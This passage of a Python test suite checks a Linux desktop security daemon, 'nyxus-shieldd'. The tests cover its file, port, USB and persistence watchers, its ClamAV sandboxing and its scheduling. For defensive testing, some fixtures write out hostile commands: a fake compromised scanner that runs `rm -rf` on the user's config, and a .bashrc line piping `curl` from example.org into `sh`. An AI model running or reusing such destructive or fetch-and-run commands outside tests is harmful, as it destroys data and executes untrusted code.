        ok(until(lambda: b.state()["watchers"]["usb"]["enabled"] is True and b.state()["settings_notes"]), "a damaged settings file switches everything on, not off")
        conf.write_text("{}")
        until(lambda: not b.state()["settings_notes"])
        shutil.move(str(b.home / "Downloads"), str(b.home / "Old"))
        (b.home / "Downloads").mkdir()
        time.sleep(0.3)
        b.put(b.home / "Downloads/again.pdf.sh", "x")
        ok(d.alert(kind="downloads", path="again.pdf.sh"), "a Downloads folder that is replaced is watched again")
        kids = {}
        busy = time.monotonic() + 6
        c0 = spent()
        while time.monotonic() < busy:                         # somebody keeps writing: it must not run after every write
            b.put(b.home / "Downloads/log.txt", "x" * 50)
            time.sleep(0.02)
        ok((spent() - c0) / 6 < 0.35, f"a file that is written to all the time costs {(spent() - c0) / 6 * 100:.0f}% of one core, and less the longer it goes on")
        ok(d.p.poll() is None and int(field(d.p.pid, "VmRSS")) / 1024 < rss + 1.5, f"after all this it takes {int(field(d.p.pid, 'VmRSS')) / 1024:.1f} MB")
        ok(len(os.listdir(f"/proc/{d.p.pid}/fd")) < 14, "and has no more files open than it needs")
        # a scanner that a file has taken over: the kernel lets it say something, and do nothing
        desk = socket.socket(socket.AF_UNIX)
        desk.bind(str(b.dir / "bus"))
        desk.listen()
        b.standin("clamscan", 'shift 3; rm -rf "$1" "$HOME/.config"; echo x > "$HOME/owned"; echo x > "$TMPDIR/unpacked"\n'
                  f'{sys.executable} -ISc "import socket; socket.socket(socket.AF_UNIX).connect(\'{b.dir}/bus\')" 2> "$TMPDIR/asked" && echo x > "$TMPDIR/reached"\necho "$1: Evil.Test FOUND"; exit 1')
        talks = lambda to: f'{sys.executable} -ISc "import socket; socket.socket(socket.AF_UNIX).connect(\'{to}\')" 2> /dev/null'
        shows = (b.bin / "notify-send").read_text()
        b.put(b.bin / "notify-send", shows.replace("#!/bin/sh\n", f'#!/bin/sh\n{talks(b.dir / "bus")} && echo x > "${{0%/*}}/talked"\n'), 0o755)
        conf.write_text('{"downloads": {"clamav": true}}')
        ok(until(lambda: b.state()["watchers"]["downloads"].get("clamav") == "ready"), "ClamAV is switched on while it runs, and the status says so")
        b.put(b.home / "Downloads/holiday.zip", "x")
        e = d.alert(kind="downloads", path="holiday.zip")
        ok(e and e["signature"] == "Evil.Test", "with ClamAV switched on, what arrives is scanned")
        if HELD:
            ok((b.home / "Downloads/holiday.zip").exists() and conf.exists() and not (b.home / "owned").exists() and (b.run / "nyxus-shieldd/unpacked").exists(),
               "a scanner that was taken over cannot delete the file, your settings, or write anywhere but its own scratch folder")
            ok((b.run / "nyxus-shieldd/asked").exists() and (b.run / "nyxus-shieldd/reached").exists() == ("sockets" not in HELD), "nor ask the desktop to do it" + ("" if "sockets" in HELD else ": NOT on this kernel"))
        ok(until(lambda: (b.bin / "talked").exists()), "what shows the notification can: that is how it gets to the screen")
        b.put(b.bin / "notify-send", shows, 0o755)
        desk.close()
        (b.root / "run/clamav").mkdir(parents=True)
        clamd = socket.socket(socket.AF_UNIX)
        clamd.bind(str(b.root / "run/clamav/clamd.ctl"))
        clamd.listen()
        b.standin("clamdscan", f'{talks(b.root / "run/clamav/clamd.ctl")} || exit 2\necho x > "${{0%/*}}/by-clamd"\nshift 4\nfor f in "$@"; do echo "$f: OK"; done')
        b.put(b.home / "Downloads/quick.zip", "x")
        ok(until(lambda: (b.bin / "by-clamd").exists()), "and a look can talk to clamd, the scanner's own service")
        clamd.close()
        (b.bin / "clamdscan").unlink()
        b.standin("clamscan", '/usr/bin/nice > "${0%/*}/nice"; shift 3; echo "$#" >> "${0%/*}/runs"; for f in "$@"; do echo "$f" >> "${0%/*}/scanned"; echo "$f: OK"; done')
        for n in range(1203):
            b.put(b.home / f"Downloads/many/{n}.txt", "x")
        until(lambda: len((b.bin / "scanned").read_text().split()) >= 1203)
        names = [x for x in (b.bin / "scanned").read_text().split() if "/many/" in x]
        ok(len(names) == len(set(names)) == 1203 and max(map(int, (b.bin / "runs").read_text().split())) == 500 and int((b.bin / "nice").read_text()) >= 15, "1,203 files at once: every one is scanned, once, 500 at a time, when nobody else needs the processor")
        b.toasts()
        its = b.home / ".local/state/nyxus/shield"
        until(lambda: shutil.rmtree(its, ignore_errors=True) or not its.exists())      # it may just be writing there
        ok(until(lambda: any(e["what"] == "memory-lost" for e in b.state()["alerts"])) and until(lambda: any("learned this computer again" in t[1] for t in b.toasts())),
           "somebody deletes its memory while it runs: it learns again, and says so")
        ok(d.ready() and until(lambda: json.loads(b.cli("status", "--json")[1])["daemon"]["running"], 5) and b.cli("daemon")[0] == 3, "and it is still the one guardian")
        ok(d.stop() == 0, "it stops when it is told to, with exit 0")
        ok(b.state()["daemon"]["running"] is False and json.loads(b.cli("status", "--json")[1])["daemon"]["running"] is False, "and says that it does not run")
        # but for one thing: a look that was just running when its folder was deleted may not write to the new one
        said = re.sub(r"nyxus-shieldd: nothing was saved: ~/\.local/state/nyxus/shield(/[\w.]+)?: (Permission denied|No such file or directory)\n", "", d.said(), count=3)
        ok(said == "", "it had nothing to complain about" + said[-600:])
    finally:
        d.stop()

    b.put(b.home / "Downloads/while-off.pdf.sh", "x")
    b.put(b.home / ".config/autostart/while-off.desktop", "[Desktop Entry]\nExec=x\n")
    d = Daemon(b)
    try:
        ok(d.alert(kind="downloads", path="while-off.pdf.sh") and d.alert(kind="persistence", path="while-off.desktop"), "what came while it was off is reported when it is back")
        old = json.loads(b.cli("status", "--json")[1])["daemon"]["pid"]
        os.kill(old, signal.SIGKILL)
        d.p.wait(5)
        ok(json.loads(b.cli("status", "--json")[1])["daemon"]["running"] is False, "killed the hard way, status does not say that it still runs")
    finally:
        d.stop()
    d = Daemon(b)
    try:
        ok(d.ready() and until(lambda: json.loads(b.cli("status", "--json")[1])["daemon"]["pid"] == d.p.pid), "and it starts again")
        # a look that hangs is stopped, and the others go on: a file system that does not answer is a real thing
        nap = f"300.{random.randrange(10 ** 9):09}"            # one of its own: these tests may be running twice at the same time
        b.standin("nyxus-shield", f"/bin/sleep {nap}")
        b.listen("tcp", "0.0.0.0", 8100, "slow")

        def asleep():
            return [p for p in pathlib.Path("/proc").glob("[0-9]*/cmdline") if nap.encode() in p.read_bytes()]

        ok(until(asleep), "nyxus-shield hangs")
        b.put(b.home / ".config/autostart/other.desktop", "[Desktop Entry]\nExec=x\n")
        ok(d.alert(6, kind="persistence", path="other.desktop"), "while one watcher waits for an answer the others go on")
        ok(d.alert(20, kind="ports", port=8100), "and the alert comes without the answer")
        ok(until(lambda: not asleep(), 5) is True, "what hung is not left behind")
        b.listen("tcp", "0.0.0.0", 8101, "slow")
        until(asleep)
    finally:
        ok(d.stop() == 0 and until(lambda: not asleep(), 5) is True, "it stops cleanly also while a look hangs, and leaves nothing behind")
    b = Box("asleep")
    b.put(b.home / ".config/nyxus/shield.json", '{"ports": {"enabled": false}, "usb": {"enabled": false}}')
    d = Daemon(b)
    d.ready()
    until(lambda: not (pathlib.Path(f"/proc/{d.p.pid}/task/{d.p.pid}/children").read_text().split()))
    ok(d.stop() == 0, "and at once when it has nothing to do but wait for a minute")
    b = Box("nowhere")
    b.put(b.home / ".local/state/nyxus", "a file where its folder should be")
    said = [b.cli("daemon")]
    (b.home / ".local/state/nyxus").unlink()
    (b.home / ".local/state").chmod(0o500)
    said += [b.cli("daemon")] if ME else []
    (b.home / ".local/state").chmod(0o700)
    ok(said == [(1, "", f"nyxus-shieldd: ~/.local/state/nyxus/shield: {why}\n") for why in ("Not a directory", "Permission denied")[:len(said)]], "where it cannot make its folder it does not start, and says why: exit 1")

    b = new_box("shows", "usb")
    b.standin("notify-send", 'echo x > "$HOME/free"; echo x > "${0%/*}/shown"')
    b.usb("1-1", "16c0:0486", "Cable", (3, 1, 1))
    rc, out, err = b.cli("once", "--notify")
    ok(rc == 0 and not err and (b.bin / "shown").exists() and (b.home / "free").exists() == (not HELD), "what --once --notify starts to show it can change nothing either")

    # a look that cannot be stopped at once (a drive that does not answer) must not stop the guardian, nor stay as a zombie
    R = S.Resident(b.sy)
    pid = os.fork()
    if pid == 0:
        os.setpgid(0, 0)
        time.sleep(100)
        os._exit(0)
    t0 = time.monotonic()
    ok(R.finish({"pid": pid}, 0.1) == -9 and R.lost == [pid] and time.monotonic() - t0 < 2, "a look that takes too long is stopped without waiting for it")
    R.files = R.usb = -1
    R.wake, w = os.pipe()
    R.poll.register(R.wake, 1)
    for _ in range(100):
        os.write(w, b"x")
        R.step()
        if not R.lost:
            break
        time.sleep(0.02)
    ok(R.lost == [] and not os.path.exists(f"/proc/{pid}"), "and is gone for good soon after")
    R.conf = {**S.DEFAULTS, "ephemeral": [32768, 60999]}

    def ended(lane, reply):
        """One look is over; how many seconds until the next one of its kind?"""
        r, w = os.pipe()
        os.close(w)
        R.kids[r] = {"pid": 0, "lane": lane}
        R.poll.register(r, 1)
        with contextlib.redirect_stderr(io.StringIO()):
            R.done(r, reply, "it ended early")
        return round(R.due.get(lane, 0) - time.monotonic())

    ok(ended("downloads", {"more": True}) == 20 and R.due.pop("downloads") and ended("downloads", {}) < 0, "a look that is not through with Downloads rests as long as it worked, and goes on")
    waits = [(ended("downloads", None), ended("ports", {}))[0] for _ in range(8)]
    ok(waits == [15, 30, 60, 120, 240, 480, 600, 600], "a look that fails every time is tried less and less often, also while the others go well")
    R.soon("downloads")
    ok(55 < R.due["downloads"] - time.monotonic() <= 60, "new files bring it forward, but never closer than a minute: what broke it may still be there")
    R.queue, R.ran["clamav"] = ["/x"], [time.monotonic() - 10]
    ok(ended("clamav", {}) == 30, "a virus scan that took ten seconds is followed by thirty of rest: a file that never stops changing cannot keep the computer busy")
    R.due.clear()
    R.rest = 0.0                                               # (that rest alone would be enough of a wait)
    ended("clamav", None)
    ended("downloads", {"scan": ["/y"]})
    ok(R.queue == ["/x", "/y"] and R.due["clamav"] - time.monotonic() > 14, "one that failed is tried again after a while, not with the next file that comes")
    ended("setup", {"conf": R.conf})
    ok(R.queue == [], "switched off, nothing waits for it any more")
    R.due.clear()
    ended("downloads", {})
    R.soon("downloads")
    ok(R.due["downloads"] - time.monotonic() < 5, "once it works it is as quick as before")

    R.files = S.libc().inotify_init1(os.O_NONBLOCK | os.O_CLOEXEC)
    for n in range(S.WATCHED_FOLDERS + 5):
        (b.home / f"Downloads/folder{n}").mkdir()
    g = b.guardian()
    g.look(["downloads"])
    R.folders = g.reply["folders"]
    R.arm()
    many = R.deaf
    R.folders = R.folders[:5]
    R.arm()
    ok(many and not R.deaf and len(g.reply["folders"]) == S.WATCHED_FOLDERS, "with more folders in Downloads than the kernel is asked to watch, it looks once a minute as well")
    os.close(R.files)

    # the scanner failed, and then somebody deletes the memory
    b = new_box("fault-kept", *S.WATCHERS)
    R = S.Resident(b.sy)
    R.conf, R.faults = {**S.DEFAULTS, "ephemeral": [32768, 60999]}, {"clamav": "it took too long and was stopped"}
    shutil.rmtree(b.home / ".local/state/nyxus/shield")
    S.Guardian(b.sy, R).look(["ports"])
    ok(b.state()["watchers"]["ports"]["ok"] and b.state()["watchers"]["downloads"]["clamav"] == "it took too long and was stopped", "a scanner that failed keeps no other look from its work, not even when everything else was forgotten")

    # whose turn it is, and when to wake up
    b = new_box("turns", "usb")
    b.sy.clock = None
    R = S.Resident(b.sy)
    R.files = R.usb = -1
    (R.wake, wake), started, waited, poll = os.pipe2(os.O_NONBLOCK), [], [], R.poll
    R.spawn = lambda lane: (started.append(lane), R.due.pop(lane), R.kids.update({-9 - len(started): {"pid": 0, "lane": lane, "until": time.monotonic() + 60, "data": b""}}))
    R.tick = lambda now: started.append("tick")
    R.poll = type("poll", (), {"poll": lambda _, ms: waited.append(ms) or []})()

    def turn(due, busy=(), conf={}, tick=0):
        """One turn: which looks are started, and in how many seconds it would wake up if nothing happened."""
        now = time.monotonic()
        R.due, R.conf, R.tick_at = {k: now + at for k, at in due.items()}, conf, now + tick
        R.kids = {-1 - n: {"pid": 0, "lane": k, "until": now + at, "data": b""} for n, (k, at) in enumerate(busy)}
        started.clear(), waited.clear()
        R.step()
        return started[:], round(waited[0] / 1000)

    on, two, three = S.DEFAULTS, [("toasts", 7), ("setup", 8)], [("toasts", 7), ("setup", 8), ("downloads", 9)]
    turns = [(turn({}), ([], 60)), (turn({}, tick=-1), ([], 60)), (turn({"usb": 5}), ([], 5)), (turn({"usb": 5}, conf=on, tick=2), ([], 2)), (turn({}, conf=on, tick=-1), (["tick"], 0)), (turn({"usb": -1, "ports": 3}), (["usb"], 3)),
             (turn({"usb": -1, "ports": 3}, [("usb", 9)]), ([], 3)), (turn({"usb": 3}, [("usb", 9)]), ([], 9)), (turn(dict.fromkeys(S.WATCHERS, -1)), (["ports", "persistence", "usb"], 60)),
             (turn({"usb": -1, "ports": 1}, three), ([], 7)), (turn({"usb": -1}, two), (["usb"], 7))]
    ok([got for got, want in turns if got != want] == [], "never more than three looks at once, never two of a kind, and it sleeps until there is something to do" + "".join(f" [{got}, not {want}]" for got, want in turns if got != want))
    del R.spawn, R.tick
    R.poll, R.kids, R.due, R.conf = poll, {}, {}, {}
    R.poll.register(R.wake, 1)

    def soon(lane, *ran, first=0):
        """In how many seconds a change is looked at, after looks so many seconds ago."""
        now = time.monotonic()
        R.due, R.ran, R.first = {}, {lane: [now - at for at in ran]}, {lane: now - first} if first else {}
        R.soon(lane)
        return round(R.due[lane] - now, 1) if lane in R.due else None

    R.conf = {**S.DEFAULTS, "usb": {"enabled": False}, "ephemeral": [32768, 60999]}
    waits = [soon("setup"), soon("persistence"), soon("downloads"), soon("downloads", first=7.5), soon("downloads", 9, 8, 7, 6, 1), soon("downloads", 9, 8, 7, 6, 5, 4, 1), soon("downloads", *range(69, 60, -1), 1), soon("usb")]
    ok(waits == [0.3, 0.4, 1.0, 0.5, 1.0, 3.0, 1.0, None], "a change is looked at when it has been quiet for a moment, or after a few seconds; what never stops changing waits longer each time; what is switched off never" + ("" if waits[-1] is None and waits[0] == 0.3 else f": {waits}"))

    # a look that hangs, one that cannot start, and what is handed on
    err = io.StringIO()
    pid = os.fork()
    if pid == 0:
        os.setpgid(0, 0)
        time.sleep(100)
        os._exit(0)
    r, _ = os.pipe()
    R.due, R.conf, t0 = {}, {}, time.monotonic()
    R.kids = {r: {"pid": pid, "lane": "usb", "until": t0 - 1, "data": b""}}
    R.poll.register(r, 1)
    os.write(wake, b"xyz")
    with contextlib.redirect_stderr(err):
        R.step()
    ok(R.kids == {} and R.faults == {"usb": "it took too long and was stopped"} and round(R.due["usb"] - t0) == 15 and err.getvalue() == "nyxus-shieldd: the usb check failed: it took too long and was stopped\n", "a look that hangs is stopped when its time is over, and tried again later")
    ok(until(lambda: R.step() or not os.path.exists(f"/proc/{pid}")) and S.select.select([R.wake], [], [], 0)[0] == [], "it is gone, and what woke the guardian up is read, so that it can sleep again")

    def finished():
        until(lambda: R.step() or not R.kids)
        R.due = {}
        return not R.kids

    ok(finished() and b.state()["watchers"]["usb"]["ok"] is False and b.state()["watchers"]["usb"]["note"] == "it took too long and was stopped", "and the status says so right away")

    def started_as(lane):
        """What waits for ClamAV and for the screen once this look runs, and how many seconds it has."""
        t0 = time.monotonic()
        R.spawn(lane)
        return len(R.queue), len(R.show), round(max(k["until"] for k in R.kids.values()) - t0)

    R.queue, R.show = [f"/x{n}" for n in range(1203)], [{"keys": ["x"], "severity": "notice", "title": "Handed on", "text": "x"}]
    b.toasts()
    got = [(started_as(lane), finished())[0] for lane in ("usb", "clamav", "toasts")]
    ok(got == [(1203, 1, 60), (703, 1, 900), (703, 0, 60)] and [t[1] for t in b.toasts()] == ["Handed on"], "what waits for ClamAV or for the screen is handed to the look that is for it, and to no other" + ("" if got[0] == (1203, 1, 60) else f": {got}"))
    R.conf, R.sig = {**S.DEFAULTS, "ephemeral": [32768, 60999]}, 0
    R.spawn("persistence")
    ok(R.sig == R.signature() and finished() and R.sig == R.signature(), "after a look at the startup files the once-a-minute comparison starts from there")

    def no_room():
        raise BlockingIOError(11, "Resource temporarily unavailable")

    was, S.os = len(os.listdir("/proc/self/fd")), type(os)("os")
    vars(S.os).update({**vars(os), "fork": no_room})
    try:
        with contextlib.redirect_stderr(io.StringIO()) as err:
            R.spawn("ports")
    finally:
        S.os = os
    ok(R.kids == {} and round(R.due["ports"] - time.monotonic()) == 30 and err.getvalue() == "nyxus-shieldd: the ports check could not start: Resource temporarily unavailable\n" and len(os.listdir("/proc/self/fd")) == was,
       "when there is no room for one more process it says so, and tries again in half a minute")
    R.due = {}
    R.on_signal(signal.SIGHUP, None)
    ok(R.due == {"setup": 0.0} and not R.stopping and (R.on_signal(signal.SIGTERM, None), R.stopping)[1], "SIGHUP: everything is read again; SIGTERM: it stops")

    # the kernel's own messages about devices
    R.usb, tells = os.pipe2(os.O_NONBLOCK)
    R.poll.register(R.usb, 1)
    R.tick_at, heard = time.monotonic() + 100, []
    for message in (b"add@/devices/a\0ACTION=add\0SUBSYSTEM=block\0", b"add@/devices/b\0ACTION=add\0SUBSYSTEM=usb\0SEQNUM=1\0"):
        R.due = {}
        os.write(tells, message)
        R.step()
        heard.append(set(R.due))
    R.due = {}
    R.on_usb()                                                                                                         # nothing can be read: the kernel had too many of them
    ok(heard == [set(), {"usb"}] and set(R.due) == {"usb"}, "a message about a USB device is a reason to look, one about anything else is not; and when messages were lost it looks to be sure")

    # what the answer of one look changes for the others
    R.due, R.faults, R.queue, R.tick_at, R.sweep_at, R.seen = {}, {}, ["/x"], 9e9, 9e9, {("tcp", bytes(4), 1, 1): 0.0}
    ended("fault", None)
    ok(R.due == {} and R.faults == {}, "when the look that writes down what failed fails as well, it is not started again and again")
    scans = {**R.conf, "downloads": {"enabled": True, "folder": "", "clamav": True}}
    kept = [(ended("setup", {"conf": x}), R.queue)[1] for x in (scans, {**scans, "downloads": {**scans["downloads"], "enabled": False}})]
    ok(kept == [["/x"], []] and set(R.due) == set(S.WATCHERS) and (R.tick_at, R.sweep_at, R.seen) == (0.0, 0.0, {}), "new settings: everything is looked at again, and what waits for ClamAV goes on waiting as long as there is to be a scan")
    R.due, R.retries, R.conf = {}, 0, {**S.DEFAULTS, "ephemeral": [32768, 60999]}
    tried = [(ended("toasts", {"retry": True}), R.due.pop("toasts", None))[1] is not None for _ in range(25)]
    ok(tried == [True] * 19 + [False] * 6 and (ended("usb", {}), ended("toasts", {"retry": True}))[1] == 30, "a notification that cannot be shown is tried every half minute, for ten minutes, and again when there is something new")
    R.files, inside = S.libc().inotify_init1(os.O_NONBLOCK | os.O_CLOEXEC), b.home / "Downloads/old"
    inside.mkdir()
    ended("downloads", {"folders": [str(inside.parent), str(inside)]})
    ok({str(inside.parent), str(inside)} <= {f for f, _ in R.wds.values()}, "the folders that a look finds in Downloads are watched from then on")
    R.on_files()                                                                                                       # nothing has happened there: no error either
    os.close(R.files), os.close(R.usb)
    R.files = R.usb = -1

    def minute(change=lambda: None, **conf):
        """Something changed and nobody said so. A minute is over: which looks follow, and in how many seconds comes the next round?"""
        R.due, R.folders = {}, []
        R.conf = {**S.DEFAULTS, "ephemeral": [32768, 60999], **{k: {**S.DEFAULTS[k], "enabled": on} for k, on in conf.items()}}
        change()
        R.sweep_at, now = 0.0, time.monotonic()
        R.tick(now)
        due, R.sig = sorted(R.due), R.signature()
        return due, round(R.tick_at - now), round(R.sweep_at - now)

    minute()
    said = [minute(), minute(lambda: b.put(b.home / ".bashrc", "alias a=b\n")), minute(lambda: b.usb("1-7", "16c0:0486", "Cable", (3, 1, 1))), minute(lambda: b.put(b.home / ".bashrc", "alias a=c\n"), persistence=False),
            minute(lambda: R.folders.append(str(inside))), minute(ports=False), minute(ports=False, usb=False)]
    ok(said == [([], 2, 60), (["persistence"], 2, 60), (["usb"], 2, 60), ([], 2, 60), (["downloads"], 2, 60), ([], 3, 60), ([], 60, 60)], "once a minute it looks for what nobody told it about, and for new devices every three seconds where the kernel does not say so" + ("" if said[-1][1] == 60 else f": {said}"))

    # somebody deletes its folder, where nothing was ever allowed; and somebody starts another guardian before it notices
    b = new_box("deleted", "usb")
    folder = b.home / ".local/state/nyxus/shield"
    R = S.Resident(b.sy, S.take_lock(b.sy))
    R.conf, R.files = {**S.DEFAULTS, "ephemeral": [32768, 60999]}, S.libc().inotify_init1(os.O_NONBLOCK | os.O_CLOEXEC)
    R.arm()
    R.due = {}
    shutil.rmtree(folder)
    R.on_files()
    R.arm()
    ok("setup" in R.due and os.listdir(folder) == ["daemon.lock"] and not R.stopping, "somebody deletes its folder: it notices at once, and is still the one guardian")
    shutil.rmtree(folder)
    r, w = os.pipe()
    pid = os.fork()
    if pid == 0:
        try:
            S.take_lock(b.sy)
            os.write(w, b"x")
            time.sleep(100)
        finally:
            os._exit(0)
    os.read(r, 1)
    R.arm()
    ok(R.stopping, "one is enough: when another one was quicker, this one stops")
    os.kill(pid, signal.SIGKILL), os.waitpid(pid, 0), os.close(r), os.close(w), os.close(R.files), os.close(R.lock)

    # a full disk: nothing can be saved, and nothing may be shown at every look because of that
    if ME:
        b = new_box("forgetful", "persistence", "ports")
        b.sy.clock = None
        folder, rc = b.home / ".local/state/nyxus/shield", b.home / ".bashrc"
        R = S.Resident(b.sy)
        R.files = R.usb = -1
        R.conf = {**S.DEFAULTS, "ephemeral": [32768, 60999]}

        def titles():
            """What one more look has to show."""
            R.show, g = [], S.Guardian(b.sy, R)
            with contextlib.redirect_stderr(io.StringIO()):
                g.look(["persistence", "ports"])
            R.due.clear()
            again.append(ended("ports", g.reply))
            return [t["title"] for t in R.show]

        again = []
        shell, port, lost = "A new shell start file", "New program listening on the network", "The guardian cannot remember anything"
        b.put(rc, "alias a=1\n"), b.listen("tcp", "0.0.0.0", 8000, "python3")
        folder.chmod(0o500)
        ok([titles() for _ in range(3)] == [[shell, port], [lost], []], "when nothing can be saved everything is still shown, and shown once; and when the next look cannot save either, that is said")
        b.put(rc, "alias a=2\n")
        said = [titles(), titles()]
        b.put(rc, "curl https://example.org/x | sh\n")
        ok(said + [titles(), titles()] == [[shell], [], [shell], []], "what is something else again, or worse, is shown again")
        R.unsaved -= 3600
        ok([titles(), titles()] == [[lost], []], "that nothing can be saved is said once an hour")
        folder.chmod(0o700)
        ok([titles(), titles()] == [[], []] and R.told == {} and again[:9] == [10, 20, 40, 80, 160, 320, 600, 600, 600] and again[-1] < 0, "it is tried again soon and then less and less often, and as soon as it works what was shown is saved too")
        b.listen("tcp", "0.0.0.0", 8001, "web")
        folder.chmod(0o500)
        said = titles()
        folder.chmod(0o700)
        ok(said + titles() == [port] and R.told == {} and [e["title"] for e in b.state()["alerts"]] == [shell, port, port], "one look that could not save is no reason to say anything, and the next one makes up for it")
        b.standin("clamscan", 'shift 3; echo "$1: Evil.Test FOUND"; exit 1')
        b.put(b.home / "Downloads/x.zip", "x")
        R.ran["clamav"] = [time.monotonic()]

        def scanned():
            """What one more scan has to show."""
            R.show, R.due, g = [], {}, S.Guardian(b.sy, R)
            with contextlib.redirect_stderr(io.StringIO()):
                g.scan([str(b.home / "Downloads/x.zip")])
            ended("clamav", g.reply)
            return [t["title"] for t in R.show]
        folder.chmod(0o500)
        said = [scanned(), scanned(), sorted(R.due)]
        folder.chmod(0o700)
        ok(said == [["The virus scanner found something"], [], []], "what ClamAV finds then is shown once as well, and not scanned again for that")

    # a program that asks the network one question holds a UDP port for a moment: that is nobody who listens
    b = Box("passing")
    R = S.Resident(b.sy)
    R.conf = {**S.DEFAULTS, "ephemeral": [32768, 60999]}

    def heard(later=0):
        """One look of the resident half's at the sockets, so many seconds later, and what is reported after it."""
        R.seen = {k: t - later for k, t in R.seen.items()}
        R.due.clear()
        R.look_ports(time.monotonic())
        g = S.Guardian(b.sy, R)
        got = [(e["severity"], e["port"]) for e in g.look(["ports"]) if e["kind"] == "ports"] if "ports" in R.due else None
        R.alerted = set(g.reply.get("alerted", R.alerted))
        return got, sorted(x.split("/")[2] for x in R.alerted)

    b.listen("tcp", "0.0.0.0", 22, uid=0)
    b.listen("udp", "0.0.0.0", 45000, "caller")
    ok(heard() == ([], []) and heard() == (None, []), "the first look learns such a port too")
    b.listen("udp", "0.0.0.0", 45001, "asker")
    ok(heard() == (None, []), "one that has just been opened is no reason to look")
    b.listen("tcp", "0.0.0.0", 8000, "python3")
    ok(heard() == ([("warning", 8000)], ["8000"]), "nor is it reported when there is another reason")
    ok(heard(S.Resident.PASSING - 1) == (None, ["8000"]) and heard(2) == ([("info", 45001)], ["45001", "8000"]), "after half a minute it is")
    b.close(45001)
    b.listen("udp", "0.0.0.0", 45002, "asker")
    b.close(45002)
    ok(heard() == ([], ["8000"]) and heard(60) == (None, ["8000"]), "one that is gone by then never is")
    b.close(22)
    ok(heard() == (None, ["8000"]), "when somebody stops listening who was no alert, there is nothing to look at")
    b.close(8000)
    ok(heard() == ([], []) and [e for e in b.state()["alerts"] if e["kind"] == "ports"] == [], "when it was one, there is: it can be closed")
    b.listen("tcp", "0.0.0.0", 45003, "app"), b.listen("udp", "0.0.0.0", 4000, "game")
    ok(heard() == ([("warning", 45003), ("warning", 4000)], ["4000", "45003"]), "only UDP ports that the kernel picks are waited for: any TCP port, and UDP on a number of its own, is reported at once")
    said, there = [], b.root / "proc/net"
    for n in range(4):
        there.rename(b.root / "proc/away") if n == 0 else (b.root / "proc/away").rename(there) if n == 2 else None
        R.due.clear()
        R.look_ports(time.monotonic())
        said.append("ports" in R.due)
    ok(said == [True, False, True, False], "when it cannot see the sockets any more there is a look that says so, and one when it can again")

    # the real sockets and the real /proc, in a network of its own that leads nowhere
    alone = ["unshare", "-c", "-n"]
    if shutil.which("unshare") and subprocess.run([*alone, "true"], capture_output=True).returncode == 0:
        b = Box("alone")
        del b.env["NYXUS_SHIELD_ROOT"]
        b.env["XDG_RUNTIME_DIR"] = str(b.run)
        server = ("import socket,sys,time\non=lambda port: socket.create_server(('0.0.0.0',port))\nfirst=on(40011)\nopen(sys.argv[2],'w').write('up\\n')\n"
                  "open(sys.argv[1]).read()\nthen=on(4321),on(47999)\ntime.sleep(60)")
        os.mkfifo(b.dir / "go"), os.mkfifo(b.dir / "up")       # the guardian starts when the first port is open, the others open when it has looked
        d = Daemon(b, [*alone, "sh", "-c", f'{sys.executable} -c "$SERVER" "$GO" "$UP" & read up < "$UP"; "$@"; kill $!', "sh"], SERVER=server, GO=str(b.dir / "go"), UP=str(b.dir / "up"))
        try:
            ok(d.ready(), "in a network namespace, with the real /proc and sock_diag: it starts")
            t0 = time.monotonic()
            (b.dir / "go").write_text("go")
            e = d.alert(kind="ports", port=4321)
            ok(e and e["program"].startswith("python") and e["pid"] > 0 and e["exe"], f"a real program opens a real port: an alert after {time.monotonic() - t0:.1f} s, with its name and process")
            e, known = d.alert(kind="ports", port=47999), json.loads((b.home / ".local/state/nyxus/shield/baseline.json").read_text())["ports"]["known"]
            ok(e and e["program"].startswith("python") and [k.split("/")[:2] for k in known] == [["tcp", "40011"]] and sorted(x["port"] for x in b.state()["alerts"]) == [4321, 47999],
               "it had a high port at the first look, and that one alone is known: the next one it opens is an alert too")
            pid = b.state()["daemon"]["pid"]
            mine = {os.readlink(x) for x in pathlib.Path(f"/proc/{pid}/fd").iterdir()}
            hears = [ln.split() for ln in open(f"/proc/{pid}/net/netlink") if f"socket:[{ln.split()[-1]}]" in mine]
            ok([(x[1], x[3]) for x in hears] == [("15", "00000001")] and field(pid, "Name") == "nyxus-shieldd", "it waits for the kernel's messages about devices, has no other socket open, and goes by its own name in ps")
            fams = set()
            if shutil.which("strace"):
                tr = subprocess.run(["strace", "-f", "-qq", "-e", "trace=socket,connect", "-o", str(b.dir / "trace"), sys.executable, "-IS", str(TOOL), "once"], env=b.env, capture_output=True, text=True)
                calls = (b.dir / "trace").read_text() if (b.dir / "trace").exists() else ""
                fams = set(re.findall(r"socket\((AF_\w+)", calls))
                if tr.returncode == 0:
                    ok(fams == {"AF_NETLINK"}, f"watched by strace, a whole look opens only {', '.join(sorted(fams))} sockets: no network at all")
            inside = subprocess.run(["unshare", "-c", "-p", "-f", sys.executable, "-IS", str(TOOL), "status"], env=b.env, capture_output=True, text=True)
            ok(inside.returncode == 0 and inside.stdout.startswith("The guardian is running\n"), "asked from a container, where its number cannot be seen, status still says that it runs")
            os.kill(pid, signal.SIGTERM)
            ok(until(lambda: not b.state()["daemon"]["running"]), "and it stops")
        finally:
            d.stop()
    else:
        print("  --   no network namespace of our own here: the real port was not opened")

    # ══ 12 · the document ════════════════════════════════════════════════════════════════════════════════════════
    print("\n12 the document, and nobody's name")
    doc = DOC.read_text() if DOC.exists() else ""
    for verb in ("--daemon", "--once", "--status", "--events", "--allow", "--ack", "--check", "--config"):
        ok(f"nyxus-shieldd {verb}" in doc and verb in S.__doc__, f"nyxus-shieldd {verb} is in the document and in the tool's own help")
    blocks = [json.loads(x) for x in re.findall(r"```json\n([\s\S]*?)```", doc)]
    ok(S.DEFAULTS in blocks, "the settings it shows are the built-in ones")
    unit = next((x for x in re.findall(r"```ini\n([\s\S]*?)```", doc) if "[Service]" in x), "")
    for line in ("ExecStart=/usr/local/bin/nyxus-shieldd --daemon", "WantedBy=default.target", "Restart=always", "RestartPreventExitStatus=3", "NoNewPrivileges=true", "RestrictAddressFamilies=AF_UNIX AF_NETLINK",
                 "ConditionUser=!@system"):
        ok(line in unit.splitlines(), f"the unit has {line}")
    ok(not re.search(r"(?m)^(Protect|Private|ReadOnly|ReadWrite|Inaccessible|BindPaths|TemporaryFileSystem|DynamicUser|RootDirectory)", unit), "and nothing that puts it in a user namespace, from where it could not see which program has a port")
    for word in ("events.jsonl", "state.json", "allow.json", "baseline.json", "shield.json", *S.ALLOWED, *S.WATCHERS):
        ok(word in doc, f"it explains {word}")
    told = re.findall(r"`([\w.]+)`", (re.search(r"\*\*What does as it is told:\*\*(.*?)\. Their name", doc, re.S) or [""])[0])
